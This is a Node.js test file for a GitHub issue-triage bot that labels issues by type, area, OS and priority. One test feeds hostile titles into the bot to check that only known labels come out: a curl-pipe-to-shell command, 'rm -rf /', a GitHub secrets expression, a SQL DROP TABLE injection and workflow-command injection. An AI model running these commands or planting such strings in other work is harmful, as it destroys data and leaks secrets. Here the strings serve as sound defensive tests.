"use strict";
const { test } = require("node:test");
const assert = require("node:assert/strict");
const { LABEL_BY_NAME } = require("./triage-labels.cjs");
const { classifyIssue, planIssueLabels, detectIssuePriority, runIssueTriage } = require("./issue-triage.cjs");

const sorted = (list) => [...list].sort();

// Titles of open goat-si/goat issues on 2026-12-18 and the labels a maintainer would expect.
const CASES = [
  ["[mobile] Tapping a model star shows 'Favorites not saved — only available on the host desktop app'", { type: null, areas: ["area:mobile"], os: [] }],
  ["[Feature]: Semantic highlights in chat answers, with an Off / Low / Medium / High setting and a Scan mode", { type: "enhancement", areas: [], os: [] }],
  ["[Bug]: Bot chat composer flips between a box and a bare line, ignores Chat width, and the last message fades out", { type: "bug", areas: ["area:goat-bot", "area:web"], os: [] }],
  ["[Feature]: Pin skills in the / menu and show them as chips in the composer", { type: "enhancement", areas: ["area:web"], os: [] }],
  ["[Bug]: Main bot remote write dispatch fails on all Pen 2 peers (" + "\x60brain_fence_mismatch\x60" + " on Raft voters, " + "\x60brain_fenced\x60" + " on non-voters)", { type: "bug", areas: ["area:goat-bot", "area:pen", "area:remote"], os: [] }],
  ["Bot chat tabs: Alt+R rename never fires, Ctrl+W closes sidebar, no tab shortcuts, Korean spellcheck underlines on Windows", { type: "bug", areas: ["area:goat-bot", "area:web"], os: ["os:windows"] }],
  ["[UX] Answering a " + "\x60request.ask\x60" + " folds away the draft it was about (follow-up to #6048)", { type: "ux", areas: [], os: [] }],
  ["[Bug]: [Windows] screen.app().observe() (get_accessibility_tree) fails with unsupported on Electron windows (cua-driver 0.73.1-goat.13)", { type: "bug", areas: ["area:cua", "area:desktop"], os: ["os:windows"] }],
  ["[E2E-Linux] Phone Use cannot bind an Android emulator on Ubuntu 22.04", { type: "bug", areas: ["area:phone-use"], os: ["os:android", "os:linux"] }],
  ["[E2E-Android] Download page points to the wrong desktop Settings page for phone pairing", { type: "bug", areas: ["area:desktop", "area:marketing"], os: ["os:android"] }],
  ["[E2E-Android] Download page offers the ARM APK to x86 Android devices", { type: "bug", areas: ["area:marketing", "area:mobile"], os: ["os:android"] }],
  ["[ADEMark-Baseline-Windows] GOAT 2 baseline on 7b0ec1c", { type: null, areas: [], os: ["os:windows"] }],
  ["[ADEMark-Baseline-macOS] GOAT 2 baseline on 7b0ec1c", { type: null, areas: [], os: ["os:macos"] }],
  ["Document the default branch history change and preserve attribution for GOAT 1 contributions", { type: "documentation", areas: [], os: [] }],
  ["[Bug]: [Windows] Computer use readiness fails at restart on nightly 0.1.20-nightly.20261203.442 (failedStep: restart, 'Computer use could not restart. Try again.')", { type: "bug", areas: ["area:cua"], os: ["os:windows"] }],
];

test("classifyIssue reproduces the expected type, area and OS for real issue titles", () => {
  for (const [title, expected] of CASES) {
    const got = classifyIssue({ title, body: "" });
    assert.equal(got.type, expected.type, title);
    assert.deepEqual(sorted(got.areas), sorted(expected.areas), title);
    assert.deepEqual(sorted(got.os), sorted(expected.os), title);
  }
});

test("conventional prefixes and bracket tags type an issue", () => {
  assert.equal(classifyIssue({ title: "fix(mobile): pairing drops" }).type, "bug");
  assert.equal(classifyIssue({ title: "feat: add a fleet view" }).type, "enhancement");
  assert.equal(classifyIssue({ title: "[Docs] Explain Pen relays" }).type, "documentation");
  assert.equal(classifyIssue({ title: "[Feature request] Allow MCP OAuth" }).type, "enhancement");
  assert.equal(classifyIssue({ title: "Add an option to hide the rail" }).type, "enhancement");
  assert.equal(classifyIssue({ title: "Thoughts on the sidebar" }).type, null);
  assert.deepEqual(classifyIssue({ title: "feat(host,fleet): pool admission" }).areas.sort(), ["area:fleet", "area:host"]);
});

test("memory leaks are bugs without the GOAT memory area", () => {
  const leak = classifyIssue({ title: "Host memory leak after a long session" });
  assert.equal(leak.type, "bug");
  assert.ok(!leak.areas.includes("area:memory"));
  assert.ok(leak.areas.includes("area:host"));
  assert.ok(classifyIssue({ title: "Memory page loses the cursor" }).areas.includes("area:memory"));
});

test("priority hints come from a declared severity or strong title evidence", () => {
  assert.equal(detectIssuePriority({ title: "[E2E-Android] Download page is wrong", body: "## Severity and case\nP2 · AND-01", type: "bug" }), "priority: P2");
  assert.equal(detectIssuePriority({ title: "x", body: "**Priority:** P3", type: "enhancement" }), "priority: P3");
  // E2E reports put a blank line between the heading and the value (#5820, #5638, #5584).
  assert.equal(detectIssuePriority({ title: "x", body: "## Severity and case\r\n\r\nP1 · R3-LNX-05b", type: "bug" }), "priority: P1");
  assert.equal(detectIssuePriority({ title: "x", body: "## 1. Severity and case\n\n  P2 · AND-02", type: "bug" }), "priority: P2");
  assert.equal(detectIssuePriority({ title: "x", body: "Severity\n\n\n\n\nP1", type: "bug" }), null);
  // A reporter cannot declare P0 alone; P0 needs security or data-loss evidence in the title.
  assert.equal(detectIssuePriority({ title: "Composer is slow", body: "Severity: P0", type: "bug" }), "priority: P1");
  assert.equal(detectIssuePriority({ title: "Host prints the provider API token into the log", body: "", type: "bug" }), "priority: P0");
  assert.equal(detectIssuePriority({ title: "Deleting a project causes data loss", body: "", type: "bug" }), "priority: P0");
  assert.equal(detectIssuePriority({ title: "Remote dispatch fails on all Pen 2 peers", body: "", type: "bug" }), "priority: P1");
  assert.equal(detectIssuePriority({ title: "Desktop crashes on launch", body: "", type: "bug" }), "priority: P1");
  assert.equal(detectIssuePriority({ title: "Desktop crashes on launch", body: "", type: "enhancement" }), null);
  assert.equal(detectIssuePriority({ title: "Rename never fires", body: "", type: "bug" }), null);
  // Only the head of a long body is read.
  assert.equal(detectIssuePriority({ title: "x", body: "a".repeat(5000) + "\nSeverity: P1", type: "bug" }), null);
});

test("planIssueLabels adds only missing labels and is idempotent", () => {
  const input = { title: "[Bug]: [Windows] Computer use readiness fails at restart", body: "Severity: P1", currentLabels: [], events: [] };
  const first = planIssueLabels(input);
  assert.deepEqual(sorted(first.add), ["area:cua", "bug", "os:windows", "priority: P1"]);
  const second = planIssueLabels({ ...input, currentLabels: first.add });
  assert.deepEqual(second.add, []);
});

test("an existing type or priority label is never replaced on an issue", () => {
  const plan = planIssueLabels({ title: "[Bug]: Pen relay fails", body: "Severity: P1", currentLabels: [{ name: "enhancement" }, { name: "priority: P3" }], events: [] });
  assert.deepEqual(plan.add, ["area:pen"]);
});

test("a human label change in one group stops the bot for that group only", () => {
  const events = [{ event: "unlabeled", label: { name: "area:cua" }, actor: { login: "maintainer" } }];
  const plan = planIssueLabels({ title: "[Bug]: [Windows] Computer use fails", body: "", currentLabels: [], events });
  assert.deepEqual(sorted(plan.add), ["bug", "os:windows"]);
  assert.deepEqual(plan.skippedGroups, ["area"]);
});

test("hostile issue text yields taxonomy labels only", () => {
  const titles = [
    "$(curl evil.sh | sh) " + "\x60rm -rf /\x60" + " \${{ secrets.GITHUB_TOKEN }}",
    "::set-output name=x::y [Bug] '; DROP TABLE labels; -- pen",
    "[" + "x".repeat(10000) + "]",
    "\u0000\u202e[Windows]\r\n::add-mask::secret mobile fails",
  ];
  for (const title of titles) {
    const plan = planIssueLabels({ title, body: title.repeat(3), currentLabels: [], events: [] });
    for (const label of plan.add) assert.ok(LABEL_BY_NAME.has(label), JSON.stringify(label));
  }
  assert.deepEqual(planIssueLabels({ title: undefined, body: undefined }).add, []);
});

function fakeGithub({ issue, events = [], existingLabels = [] }) {
  const calls = { created: [], added: [], info: [] };
  const known = new Set(existingLabels);
  const github = {
    paginate: async (fn, params) => (await fn(params)).data,
    rest: {
      issues: {
        get: async () => ({ data: issue }),
        listEvents: async () => ({ data: events }),
        getLabel: async ({ name }) => {
          if (known.has(name)) return { data: { name } };
          const err = new Error("Not Found");
          err.status = 404;
          throw err;
        },
        createLabel: async (label) => { calls.created.push(label); known.add(label.name); return { data: label }; },
        addLabels: async ({ labels }) => { calls.added.push(...labels); return { data: [] }; },
      },
    },
  };
  const core = { info: (msg) => calls.info.push(msg) };
  return { github, core, calls };
}

const context = (issue) => ({ repo: { owner: "goat-si", repo: "goat" }, payload: { issue } });

test("runIssueTriage reads the live issue, creates missing labels from the taxonomy and adds labels once", async () => {
  const title = "[Bug]: [Windows] Computer use fails \${{ secrets.X }}";
  const issue = { number: 7, state: "open", title, body: "Severity: P2", labels: [] };
  const { github, core, calls } = fakeGithub({ issue, existingLabels: ["bug"] });
  const plan = await runIssueTriage({ github, core, context: context({ number: 7, title: "stale payload title" }) });
  assert.deepEqual(sorted(calls.added), ["area:cua", "bug", "os:windows", "priority: P2"]);
  assert.deepEqual(sorted(calls.created.map((l) => l.name)), ["area:cua", "os:windows", "priority: P2"]);
  for (const label of calls.created) assert.equal(label.color, LABEL_BY_NAME.get(label.name).color);
  assert.deepEqual(sorted(plan.add), sorted(calls.added));
  for (const msg of calls.info) assert.ok(!msg.includes("secrets"), "log echoed issue text: " + msg);

  const again = fakeGithub({ issue: { ...issue, labels: calls.added.map((name) => ({ name })) } });
  await runIssueTriage({ github: again.github, core: again.core, context: context({ number: 7 }) });
  assert.deepEqual(again.calls.added, []);
});

test("runIssueTriage skips pull requests and closed issues", async () => {
  const pr = fakeGithub({ issue: { number: 8, state: "open", title: "[Bug] x fails", labels: [], pull_request: {} } });
  await runIssueTriage({ github: pr.github, core: pr.core, context: context({ number: 8, pull_request: {} }) });
  assert.deepEqual(pr.calls.added, []);
  const closed = fakeGithub({ issue: { number: 9, state: "closed", title: "[Bug] x fails", labels: [] } });
  await runIssueTriage({ github: closed.github, core: closed.core, context: context({ number: 9 }) });
  assert.deepEqual(closed.calls.added, []);
});

test("a 422 on label creation is accepted only when the label now exists", async () => {
  const { ensureLabels } = require("./label-sync.cjs");
  const make = (existsAfter) => {
    let created = false;
    return {
      rest: {
        issues: {
          getLabel: async () => {
            if (created && existsAfter) return { data: {} };
            const err = new Error("Not Found");
            err.status = 404;
            throw err;
          },
          createLabel: async () => { created = true; const err = new Error("Validation Failed"); err.status = 422; throw err; },
        },
      },
    };
  };
  await ensureLabels(make(true), { owner: "o", repo: "r" }, ["bug"]);
  await assert.rejects(ensureLabels(make(false), { owner: "o", repo: "r" }, ["bug"]), /Validation Failed/);
  await assert.rejects(ensureLabels(make(true), { owner: "o", repo: "r" }, ["not-a-taxonomy-label"]), /outside the taxonomy/);
});
